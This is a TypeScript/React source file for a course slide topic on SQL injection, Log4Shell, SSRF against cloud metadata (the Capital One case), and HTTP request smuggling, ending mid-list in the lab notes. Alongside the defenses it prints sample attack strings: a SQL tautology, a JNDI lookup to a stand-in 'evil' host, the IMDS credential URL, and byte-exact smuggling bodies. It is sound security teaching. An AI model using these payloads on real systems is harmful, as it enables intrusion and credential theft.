import type { Topic } from '@/types/content';
import { Callout } from '@/components/Callout';
import {
  CheckQuestion,
  CodeWalkthrough,
  Fragment,
  SequenceDiagram,
} from '@/primitives';
import { WebOriginAndInjectionLab } from './labs/WebOriginAndInjectionLab';

const SQL_AST_SEPARATION = `-- 1. VULNERABLE PATTERN (Dynamic String Concatenation)
-- Untrusted input alters the SQL Abstract Syntax Tree (AST):
-- query = "SELECT id, role FROM users WHERE email = '" + user_email + "'";

-- 2. SAFE PARAMETERIZED PREPARED STATEMENT (Code vs. Data Boundary)
PREPARE find_user (TEXT) AS
  SELECT id, role
  FROM users
  WHERE email = $1;

-- Driver binds user_email strictly as a typed scalar literal ($1).
-- Even quotes or SQL keywords inside $1 remain inert string data:
EXECUTE find_user('alice@example.com');`;

function ServerBoundaryThreeFlawsSvg() {
  return (
    <svg
      viewBox="0 0 840 296"
      style={{ width: '100%', height: 'auto', display: 'block', maxWidth: 840, margin: '0 auto' }}
      role="img"
      aria-label="Overview of three server-side parser and authority confusion bugs: SQL Injection and Log4Shell (data parsed as commands), SSRF against Cloud Metadata (proxy fetches internal link-local IP), and HTTP Request Smuggling (two HTTP parsers disagree on message length)"
    >
      <rect
        x="10"
        y="8"
        width="820"
        height="280"
        rx="10"
        fill="var(--bg-elevated)"
        stroke="var(--border-strong)"
        strokeWidth="1.5"
      />
      <text x="26" y="30" fontSize="12" fontWeight="700" fill="var(--text)">
        Start Here: Three Server-Side Parser &amp; Authority Bugs (Plain English)
      </text>

      {/* Card 1: SQLi & Log4Shell */}
      <rect x="26" y="48" width="252" height="176" rx="8" fill="var(--danger-soft)" stroke="var(--danger)" strokeWidth="1.5" />
      <text x="40" y="70" fontSize="10.6" fontWeight="700" fill="var(--danger)">
        1. Injection (SQLi &amp; Log4Shell)
      </text>
      <text x="40" y="88" fontSize="9.2" fill="var(--text-secondary)">
        User text is accidentally executed
      </text>
      <text x="40" y="102" fontSize="9.2" fill="var(--text-secondary)">
        as database SQL or log lookup code.
      </text>
      <rect x="40" y="114" width="224" height="52" rx="5" fill="var(--bg-elevated)" stroke="var(--danger-border)" />
      <text x="50" y="133" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--danger)">
        SQLi: &apos; OR &apos;1&apos;=&apos;1
      </text>
      <text x="50" y="152" fontSize="8.5" fontFamily="var(--font-mono)" fill="var(--danger)">
        Log4j: $&#123;jndi:ldap://evil/x&#125;
      </text>
      <text x="40" y="186" fontSize="9.1" fontWeight="700" fill="var(--ok)">
        Fix: Separate code from data
      </text>
      <text x="40" y="202" fontSize="8.8" fill="var(--text-secondary)">
        Prepared SQL ($1) + no log lookups.
      </text>

      {/* Card 2: SSRF */}
      <rect x="294" y="48" width="252" height="176" rx="8" fill="var(--warn-soft)" stroke="var(--warn)" strokeWidth="1.5" />
      <text x="308" y="70" fontSize="10.6" fontWeight="700" fill="var(--warn)">
        2. SSRF (Cloud Metadata Theft)
      </text>
      <text x="308" y="88" fontSize="9.2" fill="var(--text-secondary)">
        Attacker tricks a server into fetching
      </text>
      <text x="308" y="102" fontSize="9.2" fill="var(--text-secondary)">
        an internal-only URL on its behalf.
      </text>
      <rect x="308" y="114" width="224" height="52" rx="5" fill="var(--bg-elevated)" stroke="var(--warn-border)" />
      <text x="318" y="133" fontSize="8.7" fontFamily="var(--font-mono)" fill="var(--warn)">
        Target: 169.254.169.254
      </text>
      <text x="318" y="152" fontSize="8.5" fill="var(--text-secondary)">
        Local EC2 endpoint holding IAM keys
      </text>
      <text x="308" y="186" fontSize="9.1" fontWeight="700" fill="var(--ok)">
        Fix: IMDSv2 session token
      </text>
      <text x="308" y="202" fontSize="8.8" fill="var(--text-secondary)">
        PUT token + hop limit 1 + allowlist.
      </text>

      {/* Card 3: HTTP Request Smuggling */}
      <rect x="562" y="48" width="252" height="176" rx="8" fill="var(--accent-soft)" stroke="var(--accent)" strokeWidth="1.5" />
      <text x="576" y="70" fontSize="10.6" fontWeight="700" fill="var(--accent)">
        3. HTTP Request Smuggling
      </text>
      <text x="576" y="88" fontSize="9.2" fill="var(--text-secondary)">
        Two servers disagree on where one
      </text>
      <text x="576" y="102" fontSize="9.2" fill="var(--text-secondary)">
        HTTP/1.1 message ends on a wire.
      </text>
      <rect x="576" y="114" width="224" height="52" rx="5" fill="var(--bg-elevated)" stroke="var(--accent-border)" />
      <text x="586" y="133" fontSize="8.7" fontFamily="var(--font-mono)" fill="var(--accent)">
        Content-Length: 32 (byte count)
      </text>
      <text x="586" y="152" fontSize="8.7" fontFamily="var(--font-mono)" fill="var(--danger)">
        Transfer-Encoding: chunked
      </text>
      <text x="576" y="186" fontSize="9.1" fontWeight="700" fill="var(--ok)">
        Fix: Reject ambiguous headers
      </text>
      <text x="576" y="202" fontSize="8.8" fill="var(--text-secondary)">
        Return 400 or use end-to-end HTTP/2.
      </text>

      {/* Bottom unifying rule */}
      <rect x="26" y="238" width="788" height="36" rx="7" fill="var(--ok-soft)" stroke="var(--ok-border)" />
      <text x="420" y="260" textAnchor="middle" fontSize="10.1" fontWeight="650" fill="var(--ok)">
        One Root Lesson: Every bug above happens when two components interpret the same bytes under different rules.
      </text>
    </svg>
  );
}

function HttpSmugglingClTeSvg() {
  return (
    <svg
      viewBox="0 0 840 344"
      style={{ width: '100%', height: 'auto', display: 'block', maxWidth: 840, margin: '0 auto' }}
      role="img"
      aria-label="HTTP/1.1 CL.TE request smuggling exact 32-byte worked trace where frontend reverse proxy reads Content-Length 32 bytes and backend origin stops at 0-length chunk after 5 bytes, leaving 27 bytes GET /admin HTTP/1.1 X-A: 1 buffered for the next victim request"
    >
      <defs>
        <marker id="smug-arr-warn" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--warn)" />
        </marker>
        <marker id="smug-arr-danger" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--danger)" />
        </marker>
      </defs>

      <rect
        x="10"
        y="8"
        width="820"
        height="328"
        rx="10"
        fill="var(--bg-elevated)"
        stroke="var(--border-strong)"
        strokeWidth="1.5"
      />

      <text x="26" y="32" fontSize="12" fontWeight="700" fill="var(--text)">
        HTTP/1.1 CL.TE Smuggling — Exact 32-Byte Split Trace on a Keep-Alive Socket
      </text>

      {/* Incoming Ambiguous HTTP Frame */}
      <rect x="24" y="48" width="256" height="178" rx="8" fill="var(--warn-soft)" stroke="var(--warn)" strokeWidth="1.5" />
      <text x="152" y="70" textAnchor="middle" fontSize="11" fontWeight="700" fill="var(--warn)">
        Ambiguous Request (32B Body)
      </text>
      <rect x="36" y="82" width="232" height="130" rx="6" fill="var(--bg-elevated)" stroke="var(--border)" />
      <text x="46" y="100" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--text)">
        POST /search HTTP/1.1
      </text>
      <text x="46" y="116" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--accent)">
        Content-Length: 32
      </text>
      <text x="46" y="132" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--danger)">
        Transfer-Encoding: chunked
      </text>
      <text x="46" y="152" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--ok)">
        0\r\n\r\n — bytes 0..4 (5B)
      </text>
      <text x="46" y="170" fontSize="8.8" fontWeight="700" fontFamily="var(--font-mono)" fill="var(--danger)">
        GET /admin HTTP/1.1\r\n (21B)
      </text>
      <text x="46" y="187" fontSize="8.8" fontWeight="700" fontFamily="var(--font-mono)" fill="var(--danger)">
        X-A: 1 — bytes 26..31 (6B)
      </text>
      <text x="46" y="203" fontSize="8.2" fill="var(--text-muted)">
        Total body: 5 + 21 + 6 = 32 bytes
      </text>

      {/* Frontend Reverse Proxy */}
      <line x1="280" y1="136" x2="310" y2="136" stroke="var(--warn)" strokeWidth="2.2" markerEnd="url(#smug-arr-warn)" />
      <rect x="316" y="48" width="212" height="178" rx="8" fill="var(--accent-soft)" stroke="var(--accent)" strokeWidth="1.5" />
      <text x="422" y="70" textAnchor="middle" fontSize="11" fontWeight="700" fill="var(--accent)">
        Frontend Proxy (CL)
      </text>
      <text x="422" y="92" textAnchor="middle" fontSize="9.4" fontFamily="var(--font-mono)" fill="var(--text)">
        Reads Content-Length: 32
      </text>
      <rect x="330" y="106" width="184" height="60" rx="6" fill="var(--bg-elevated)" stroke="var(--border)" />
      <text x="422" y="129" textAnchor="middle" fontSize="9.2" fill="var(--text-secondary)">
        Consumes bytes 0..31
      </text>
      <text x="422" y="147" textAnchor="middle" fontSize="9.2" fill="var(--text-secondary)">
        as 1 single POST body
      </text>
      <text x="422" y="186" textAnchor="middle" fontSize="9" fontFamily="var(--font-mono)" fill="var(--accent)">
        Forwards all 32B onto
      </text>
      <text x="422" y="203" textAnchor="middle" fontSize="9" fontFamily="var(--font-mono)" fill="var(--accent)">
        shared keep-alive pool
      </text>

      {/* Backend Origin */}
      <line x1="528" y1="136" x2="558" y2="136" stroke="var(--danger)" strokeWidth="2.2" markerEnd="url(#smug-arr-danger)" />
      <rect x="564" y="48" width="248" height="178" rx="8" fill="var(--danger-soft)" stroke="var(--danger)" strokeWidth="1.5" />
      <text x="688" y="70" textAnchor="middle" fontSize="11" fontWeight="700" fill="var(--danger)">
        Backend Origin (TE)
      </text>
      <text x="688" y="92" textAnchor="middle" fontSize="9.4" fontFamily="var(--font-mono)" fill="var(--text)">
        Reads chunked TE first
      </text>
      <rect x="578" y="106" width="220" height="60" rx="6" fill="var(--bg-elevated)" stroke="var(--danger-border)" />
      <text x="688" y="128" textAnchor="middle" fontSize="9.2" fill="var(--text)">
        Stops after 5B (0\r\n\r\n)!
      </text>
      <text x="688" y="147" textAnchor="middle" fontSize="9.1" fontWeight="700" fill="var(--danger)">
        Bytes 5..31 (27B) stay queued
      </text>
      <text x="688" y="186" textAnchor="middle" fontSize="9" fontFamily="var(--font-mono)" fill="var(--danger)">
        Next victim GET /home splices
      </text>
      <text x="688" y="203" textAnchor="middle" fontSize="9" fontFamily="var(--font-mono)" fill="var(--danger)">
        into X-A: 1GET /home + Cookie!
      </text>

      {/* Bottom Mitigation Bar */}
      <rect x="24" y="242" width="788" height="78" rx="8" fill="var(--ok-soft)" stroke="var(--ok-border)" />
      <text x="40" y="264" fontSize="10.6" fontWeight="700" fill="var(--ok)">
        Structural Defenses (RFC 9112 Section 6.3 &amp; HTTP Desync Mitigations):
      </text>
      <text x="40" y="284" fontSize="9.6" fill="var(--text-secondary)">
        1. Reject messages carrying both Content-Length and Transfer-Encoding with 400 Bad Request — never forward ambiguity.
      </text>
      <text x="40" y="303" fontSize="9.6" fill="var(--text-secondary)">
        2. Use end-to-end HTTP/2 (explicit binary length frames) without H2-to-H1.1 downgrade on backend keep-alive pools.
      </text>
    </svg>
  );
}

export const injectionSsrfAndSmugglingTopic: Topic = {
  id: 'injection-ssrf-and-smuggling',
  number: '6.3',
  title: 'Injection, SSRF (Capital One) & HTTP Request Smuggling',
  summary:
    'Prevent Structured Query Language Injection (SQLi) and Log4Shell (CVE-2021-44228) via strict code-vs-data boundaries, eliminate Server-Side Request Forgery (SSRF) metadata theft with AWS IMDSv2, and close HTTP Request Smuggling parser desyncs.',
  status: 'ready',
  sections: [
    {
      id: 'injection-ssrf-smuggling-internals',
      number: '6.3',
      title: 'Injection, SSRF & HTTP Request Smuggling',
      depth: 'internals',
      summary:
        'Unify SQLi, Log4Shell, SSRF, and HTTP Request Smuggling under one structural lesson: parser confusion across trust boundaries—then test your predictions in the interactive POE simulator.',
      prerequisites: ['6.2', 'sec-01-threat-modeling'],
      terms: [
        'Structured Query Language Injection (SQLi)',
        'Abstract Syntax Tree (AST) Separation',
        'Log4Shell (CVE-2021-44228)',
        'Java Naming and Directory Interface (JNDI)',
        'Server-Side Request Forgery (SSRF)',
        'Instance Metadata Service (IMDSv1 / IMDSv2)',
        'HTTP Request Smuggling (CL.TE / TE.CL / H2.1)',
      ],
      slides: [
        {
          id: 'injection-ssrf-smuggling-onramp',
          title: 'Start Here: Plain-English Map of Injection, SSRF & Request Smuggling',
          subtitle: 'Before code and byte traces, meet the three ways servers misread untrusted network input',
          tag: '6.3 · Concept · Zero-Jargon On-Ramp',
          fragments: 1,
          takeaway:
            'SQLi, Log4Shell, SSRF, and HTTP Request Smuggling all stem from one bug class: mixing untrusted bytes with control instructions or letting two parsers disagree on message boundaries.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.78rem' }}>
              <Fragment index={0}>
                <ServerBoundaryThreeFlawsSvg />
              </Fragment>
              <Fragment index={1}>
                <div
                  style={{
                    display: 'grid',
                    gridTemplateColumns: 'repeat(2, minmax(0, 1fr))',
                    gap: '0.65rem',
                  }}
                >
                  <div className="panel-box" style={{ minWidth: 0, borderColor: 'var(--accent-border)' }}>
                    <div className="panel-box-title" style={{ color: 'var(--accent)' }}>
                      Quick Framing Terms (Inline — No Cross-Book Lookup)
                    </div>
                    <p style={{ margin: 0, fontSize: '0.79rem', color: 'var(--text-secondary)', lineHeight: 1.5 }}>
                      <strong>TLS / HTTPS:</strong> Encryption wrapper around HTTP so network eavesdroppers cannot read
                      requests. <strong>HTTP/1.1 Framing:</strong> How a server finds where one HTTP message stops and
                      the next begins on a reused TCP connection—either by counting bytes (
                      <code>Content-Length</code>) or reading hex-sized pieces ending with <code>0\r\n\r\n</code> (
                      <code>Transfer-Encoding: chunked</code>). <strong>HTTP/2:</strong> Newer binary protocol using
                      explicit length-prefixed frames instead of ambiguous text headers.
                    </p>
                  </div>
                  <div className="panel-box" style={{ minWidth: 0, borderColor: 'var(--ok-border)' }}>
                    <div className="panel-box-title" style={{ color: 'var(--ok)' }}>
                      AST, JNDI &amp; Cloud Metadata (Plain English)
                    </div>
                    <p style={{ margin: 0, fontSize: '0.79rem', color: 'var(--text-secondary)', lineHeight: 1.5 }}>
                      <strong>AST (Abstract Syntax Tree):</strong> The parsed tree of grammar commands (SELECT, WHERE)
                      built before a database runs a query. <strong>JNDI:</strong> A Java directory lookup feature that
                      Log4j2 (CVE-2021-44228) accidentally ran on logged strings like{' '}
                      <code>User-Agent</code>. <strong>IMDS (<code>169.254.169.254</code>):</strong> A local-only
                      virtual HTTP server inside every cloud VM that hands out temporary cloud access keys (IAM
                      credentials) to software running on that VM.
                    </p>
                  </div>
                </div>
              </Fragment>
            </div>
          ),
          notes: (
            <div>
              <p>
                Sections 6.1 and 6.2 focused on attacks inside the <em>browser</em>. Section 6.3 moves across the
                network to the <em>server</em>—and introduces three famous vulnerability families in plain English
                across the top row:
              </p>
              <ol>
                <li>
                  <strong>Card 1 (Red — Injection):</strong> Suppose a login query glues user text directly into SQL.
                  Typing <code>&apos; OR &apos;1&apos;=&apos;1</code> turns a password check into &ldquo;always
                  true.&rdquo; In <strong>Log4Shell (2021)</strong>, the same mistake happened in a logging library:
                  logging a header like <code>$&#123;jndi:ldap://evil/x&#125;</code> told Java to call an external
                  directory server!
                </li>
                <li>
                  <strong>Card 2 (Amber — SSRF):</strong> A cloud VM can reach an internal-only address,{' '}
                  <code>169.254.169.254</code>, which hands out temporary cloud credentials. If an attacker tricks a
                  public web proxy into fetching that URL, the proxy hands over the keys.
                </li>
                <li>
                  <strong>Card 3 (Blue — HTTP Request Smuggling):</strong> When a frontend proxy and backend server
                  reuse the same TCP wire for multiple users, they must agree on where one HTTP/1.1 message ends. If
                  one counts <code>Content-Length</code> bytes and the other reads <code>Transfer-Encoding: chunked</code>
                  , leftover bytes spill into the next customer&apos;s request.
                </li>
              </ol>
              <p>
                Advance the highlight to read brief self-contained definitions for <strong>TLS/HTTPS</strong>,{' '}
                <strong>HTTP/1.1 framing</strong>, <strong>AST</strong>, <strong>JNDI</strong>, and{' '}
                <strong>IMDS</strong> right on the slide—you do not need to open another book before moving on.
              </p>
            </div>
          ),
        },
        {
          id: 'sqli-and-log4shell-ast',
          title: 'Code vs. Data Separation: Parameterized SQL & Log4Shell (CVE-2021-44228)',
          subtitle: 'Structured Query Language (SQL) injection happens whenever untrusted input is re-parsed as grammar instead of inert data',
          tag: '6.3 · Internals · Parser ASTs',
          fragments: 1,
          takeaway:
            'Prepared statements compile the SQL Abstract Syntax Tree (AST) before binding data; never evaluate template lookups inside untrusted log strings.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.85rem' }}>
              <Fragment index={0}>
                <CodeWalkthrough
                  title="SQL Abstract Syntax Tree (AST) Separation via Parameterized Statements"
                  filename="find_user.sql"
                  language="sql"
                  code={SQL_AST_SEPARATION}
                  steps={[
                    {
                      title: 'Why string concatenation breaks trust boundaries',
                      lines: [1, 2, 3],
                      tag: 'BUG',
                      explanation:
                        'When user input is concatenated before SQL parsing, quotes or SQL operators mutate the parsed Abstract Syntax Tree (AST)—turning data into database commands.',
                    },
                    {
                      title: 'Pre-compile the query structure with placeholders',
                      lines: [5, 6, 7, 8, 9],
                      tag: 'AST LOCKED',
                      explanation:
                        'PREPARE fixes the SQL grammar tree once inside the database engine. The placeholder $1 can represent only a single scalar value node, never a keyword or join.',
                    },
                    {
                      title: 'Bind untrusted values strictly as typed data',
                      lines: [11, 12, 13],
                      tag: 'SAFE DATA',
                      explanation:
                        'EXECUTE passes the user string out-of-band in the wire protocol. Even malformed quotes remain literal text inside $1—completely immune to SQL injection.',
                    },
                  ]}
                />
              </Fragment>
              <Fragment index={1}>
                <Callout kind="research" title="Log4Shell (CVE-2021-44228): Untrusted Template Evaluation in Logs">
                  In 2021, Apache Log4j2 defaulted to evaluating <code>$&#123;...&#125;</code> message lookups inside
                  logged strings—including attacker-controlled HTTP headers like <code>User-Agent</code>. A lookup
                  targeting the Java Naming and Directory Interface (JNDI) over Lightweight Directory Access Protocol
                  (LDAP) caused servers to connect out to untrusted directory servers and resolve remote objects.
                  Setting <code>log4j2.formatMsgNoLookups=true</code> only mitigated <code>2.10–2.14.1</code> message
                  lookups and was bypassed in <code>2.15.0</code> via non-default <code>PatternLayout</code> context
                  lookups (<code>$&#123;ctx:...&#125;</code>, <code>CVE-2021-45046</code>); subsequent fixes (
                  <code>CVE-2021-45105</code>, <code>CVE-2021-44832</code>) required stripping <code>JndiLookup</code>{' '}
                  and upgrading to Log4j <code>2.17.1+</code>.
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <div>
              <p>
                Click through the three highlighted blocks in <code>find_user.sql</code> to watch how a database
                separates <strong>code</strong> from <strong>data</strong>:
              </p>
              <ol>
                <li>
                  <strong>Lines 1–3 (Vulnerable concatenation):</strong> If <code>user_email</code> is{' '}
                  <code>&apos; OR &apos;1&apos;=&apos;1</code>, gluing strings together before parsing produces{' '}
                  <code>WHERE email = &apos;&apos; OR &apos;1&apos;=&apos;1&apos;</code>. The attacker just rewrote the
                  database&apos;s <strong>Abstract Syntax Tree (AST)</strong> from &ldquo;find one email&rdquo; into
                  &ldquo;return every user row.&rdquo;
                </li>
                <li>
                  <strong>Lines 5–9 (<code>PREPARE</code>):</strong> The database compiles the SQL grammar tree first,
                  leaving a locked placeholder slot <code>$1</code>. That slot can only hold a single value leaf—it can
                  never become an <code>OR</code> operator or a <code>UNION SELECT</code>.
                </li>
                <li>
                  <strong>Lines 11–13 (<code>EXECUTE</code>):</strong> The database driver sends{' '}
                  <code>user_email</code> separately over the protocol wire. Even quotes, semicolons, or SQL keywords
                  inside <code>$1</code> stay harmless plain text.
                </li>
              </ol>
              <p>
                One practical caveat: placeholders like <code>$1</code> only work for scalar <em>values</em>, not table
                names, column names, or <code>ORDER BY</code> directions—validate dynamic identifiers against a strict
                allowlist. And read the <strong>Log4Shell</strong> callout below: it is the exact same root bug inside a
                Java logging library, proving why we must never evaluate template expressions inside untrusted text.
              </p>
            </div>
          ),
          references: [
            {
              label: 'CVE-2021-44228 — Apache Log4j2 JNDI Lookup Vulnerability',
              venue: 'NVD / Apache Security',
              year: 2021,
            },
          ],
        },
        {
          id: 'ssrf-capital-one-imdsv2',
          title: 'Server-Side Request Forgery (SSRF) & Capital One (2019): IMDSv1 -> IMDSv2',
          subtitle: 'When a public proxy becomes a Confused Deputy for the link-local Instance Metadata Service (IMDS)',
          tag: '6.3 · SOTA & Failures · Cloud Boundary',
          fragments: 1,
          takeaway:
            'Require AWS Instance Metadata Service v2 (IMDSv2: PUT /latest/api/token + X-aws-ec2-metadata-token + IP hop limit 1) alongside egress allowlists so SSRF proxies cannot steal IAM role keys.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.85rem' }}>
              <Fragment index={0}>
                <SequenceDiagram
                  title="Capital One (2019) IMDSv1 SSRF vs. AWS Instance Metadata Service (IMDSv2) Session Defense"
                  actors={[
                    { id: 'ext', label: 'External Caller', sublabel: 'Untrusted Internet' },
                    { id: 'proxy', label: 'WAF / App Proxy', sublabel: 'EC2 Host (Confused Deputy)' },
                    { id: 'imds', label: 'AWS IMDS', sublabel: 'Instance Metadata Service (169.254.169.254)' },
                  ]}
                  steps={[
                    {
                      from: 'ext',
                      to: 'proxy',
                      label: 'Supplies URL=http://169.254.169.254/latest/meta-data/iam/...',
                      detail: 'In Capital One (2019), a misconfigured Web Application Firewall (WAF) / reverse proxy accepted a target URL pointing to the link-local metadata IP.',
                      kind: 'fault',
                    },
                    {
                      from: 'proxy',
                      to: 'imds',
                      label: 'IMDSv1: Plain HTTP GET (no session header)',
                      detail: 'IMDSv1 trusts any local HTTP GET from the EC2 host—returning temporary Identity and Access Management (IAM) credentials that the proxy echoes outward.',
                      kind: 'fault',
                    },
                    {
                      from: 'proxy',
                      to: 'imds',
                      label: 'IMDSv2 Step 1: PUT /latest/api/token (TTL header, HopLimit=1)',
                      detail: 'Legitimate host software issues PUT with X-aws-ec2-metadata-token-ttl-seconds; HttpPutResponseHopLimit=1 drops packets at hop 2, blocking bridged containers/Pods and NAT routers.',
                      kind: 'normal',
                    },
                    {
                      from: 'imds',
                      to: 'proxy',
                      label: 'IMDSv2 Step 2: GET requires X-aws-ec2-metadata-token -> 401 on SSRF',
                      detail: 'An on-host SSRF proxy (1 hop away, like Capital One’s WAF) is stopped because plain-GET proxies cannot issue the PUT session handshake and custom token header.',
                      kind: 'return',
                    },
                  ]}
                />
              </Fragment>
              <Fragment index={1}>
                <Callout kind="invariant" title="SSRF as a Network Confused Deputy">
                  In Hardy&apos;s Confused Deputy terms, the EC2 proxy holds ambient network reachability to{' '}
                  <code>169.254.169.254</code> and internal Virtual Private Cloud (VPC) services. Defense-in-depth
                  requires three controls: disable <code>IMDSv1</code> (enforce <code>IMDSv2</code> with{' '}
                  <code>HttpPutResponseHopLimit=1</code> for container/NAT isolation alongside <code>PUT</code> +
                  custom-header token binding for on-host proxies), validate outbound URLs against resolved IP
                  deny-lists (blocking RFC 1918, loopback, and <code>169.254.0.0/16</code> without TOCTOU DNS
                  rebinding), and apply least-privilege IAM roles.
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <div>
              <p>
                Walk down the four arrows in the sequence diagram to compare how the <strong>2019 Capital One</strong>{' '}
                breach worked under <strong>IMDSv1</strong> versus how <strong>IMDSv2</strong> closes it:
              </p>
              <ol>
                <li>
                  <strong>Arrow 1 (Caller supplies internal IP):</strong> A public-facing Web Application Firewall (WAF)
                  / reverse proxy running on an AWS EC2 virtual machine accepted an untrusted URL pointing at{' '}
                  <code>169.254.169.254</code> (the cloud&apos;s link-local metadata server—reachable only from inside
                  that VM).
                </li>
                <li>
                  <strong>Arrow 2 (IMDSv1 — plain <code>GET</code>):</strong> IMDSv1 assumed any HTTP <code>GET</code>{' '}
                  arriving locally came from trusted host software. It returned temporary <strong>IAM</strong> cloud
                  access keys, which the proxy echoed straight back to the attacker!
                </li>
                <li>
                  <strong>Arrow 3 (IMDSv2 Step 1 — <code>PUT</code> token handshake):</strong> IMDSv2 forces callers to
                  first mint a short-lived session token using <code>PUT /latest/api/token</code> with header{' '}
                  <code>X-aws-ec2-metadata-token-ttl-seconds: 21600</code>. Setting{' '}
                  <code>HttpPutResponseHopLimit=1</code> ensures the reply dies after 1 network hop, blocking bridged
                  containers or NAT routers.
                </li>
                <li>
                  <strong>Arrow 4 (IMDSv2 Step 2 — <code>401</code> on tokenless <code>GET</code>):</strong> Every
                  subsequent <code>GET</code> must carry <code>X-aws-ec2-metadata-token: $TOKEN</code>. An open-GET
                  SSRF proxy cannot perform the <code>PUT</code> + custom header dance, so IMDSv2 rejects it with{' '}
                  <code>401 Unauthorized</code>.
                </li>
              </ol>
              <p>
                Remember the second lesson from the Capital One postmortem: stolen keys only hurt as much as their
                permissions allow. Because that EC2 instance&apos;s IAM role had overly broad S3 read access, one SSRF
                bug became a mass data breach—always pair <strong>IMDSv2</strong> with egress IP blocking (no private
                RFC 1918 / loopback / link-local IPs) and Least Privilege IAM roles.
              </p>
            </div>
          ),
          references: [
            {
              label: 'AWS EC2 Documentation — Transition to Instance Metadata Service Version 2 (IMDSv2)',
              venue: 'Amazon Web Services',
              year: 2019,
            },
          ],
        },
        {
          id: 'http-request-smuggling-desync',
          title: 'HTTP Request Smuggling: CL.TE, TE.CL & HTTP/2 Downgrade Desync',
          subtitle: 'When reverse proxies and backend origin pools disagree on where one HTTP message ends',
          tag: '6.3 · Internals · RFC 9112 & Desync',
          fragments: 1,
          takeaway:
            'Reject ambiguous Content-Length + Transfer-Encoding requests (400 Bad Request) and avoid downgrading HTTP/2 to HTTP/1.1 across shared backend pools.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.78rem' }}>
              <Fragment index={0}>
                <HttpSmugglingClTeSvg />
              </Fragment>
              <Fragment index={1}>
                <Callout kind="production" title="Exact Byte Split: CL.TE vs. TE.CL & H2.1 Downgrade">
                  In the <strong>CL.TE</strong> diagram above, the 32-byte body is{' '}
                  <code>0\r\n\r\nGET /admin HTTP/1.1\r\nX-A: 1</code>: the frontend reads all <code>32B</code> (
                  <code>Content-Length: 32</code>), while the backend stops at the 5-byte terminator{' '}
                  <code>0\r\n\r\n</code>, leaving <strong>27 bytes</strong> queued to prefix the next victim&apos;s
                  request! In <strong>TE.CL</strong>, roles flip: the frontend reads a full 38-byte chunked body (
                  <code>1b\r\nGET /admin HTTP/1.1\r\nX-A: 1\r\n0\r\n\r\n</code>), while the backend stops after{' '}
                  <code>Content-Length: 4</code> (<code>1b\r\n</code>), leaving <strong>34 bytes</strong> queued. Even{' '}
                  <strong>HTTP/2</strong> edges suffer <strong>H2.1 desync</strong> if they downgrade binary H2 frames
                  to HTTP/1.1 upstream without stripping injected <code>Transfer-Encoding</code>, mismatched{' '}
                  <code>Content-Length</code>, or Carriage Return Line Feed (CRLF) characters.
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <div>
              <p>
                Trace the <strong>exact 32-byte split</strong> inside the diagram from left to right. Every single byte
                is accounted for (note that <code>\r\n</code> counts as 2 bytes—carriage return plus line feed):
              </p>
              <ul>
                <li>
                  <strong>Bytes 0–4 (5 bytes):</strong> <code>0\r\n\r\n</code> — In{' '}
                  <code>Transfer-Encoding: chunked</code>, a chunk size of <code>0</code> followed by a blank line
                  signals &ldquo;end of HTTP message.&rdquo;
                </li>
                <li>
                  <strong>Bytes 5–25 (21 bytes):</strong> <code>GET /admin HTTP/1.1\r\n</code> — The start of a secret
                  second request aimed at an internal admin endpoint.
                </li>
                <li>
                  <strong>Bytes 26–31 (6 bytes):</strong> <code>X-A: 1</code> — An unfinished dummy header with no
                  trailing newline!
                </li>
              </ul>
              <p>
                Now watch the two middle/right boxes disagree: the <strong>Frontend Proxy (blue)</strong> trusts{' '}
                <code>Content-Length: 32</code>, so it treats all 32 bytes as one harmless <code>POST /search</code>{' '}
                body and forwards them onto a reused keep-alive TCP socket. The <strong>Backend Origin (red)</strong>{' '}
                trusts <code>Transfer-Encoding: chunked</code>, stops after just 5 bytes (<code>0\r\n\r\n</code>), and
                leaves the remaining <strong>27 bytes</strong> sitting unread in the socket buffer! When the next victim
                sends <code>GET /home HTTP/1.1</code> with their session cookie, the backend glues it right onto{' '}
                <code>X-A: 1</code>—turning the victim&apos;s request line into a harmless header value while running
                the attacker&apos;s <code>GET /admin</code> using the victim&apos;s cookie.
              </p>
              <p>
                <strong>RFC 9112 Section 6.3</strong> mandates the clean fix: any server receiving both{' '}
                <code>Transfer-Encoding</code> and <code>Content-Length</code> MUST reject it with{' '}
                <code>400 Bad Request</code> (or close the socket), and edge proxies should speak end-to-end{' '}
                <strong>HTTP/2</strong> instead of downgrading to HTTP/1.1 across shared backend pools.
              </p>
            </div>
          ),
          references: [
            {
              label: 'RFC 9112 — HTTP/1.1 (Message Body Length & Request Smuggling Rules)',
              authors: 'R. Fielding, M. Nottingham, J. Reschke',
              venue: 'IETF',
              year: 2022,
            },
            {
              label: 'HTTP Desync Attacks: Request Smuggling Reborn',
              authors: 'J. Kettle',
              venue: 'Black Hat USA',
              year: 2019,
            },
          ],
        },
        {
          id: 'lab-web-origin-injection',
          title: 'Interactive Lab: CL.TE Smuggling, CORS Reflection & IMDSv1 vs. IMDSv2',
          subtitle: 'Predict the boundary verdict at Step 0, then trace wire framing and metadata gates step by step',
          tag: '6.3 · Interactive POE Lab',
          takeaway:
            'Every web boundary failure—CL.TE desync, permissive CORS reflection, and IMDSv1 SSRF—stems from mismatched parser or authority assumptions between hops.',
          visual: <WebOriginAndInjectionLab />,
          notes: (
            <div>
              <p>
                This interactive lab uses the <strong>Predict–Observe–Explain (POE)</strong> loop. At{' '}
                <strong>Step 0 (Inspect &amp; Predict)</strong>, pick one of the three outcome buttons (<em>SOP / Data
                Leak</em>, <em>Queue Desync Poison</em>, or <em>Blocked at Boundary</em>) before clicking{' '}
                <strong>Next</strong>.
              </p>
              <ol>
                <li>
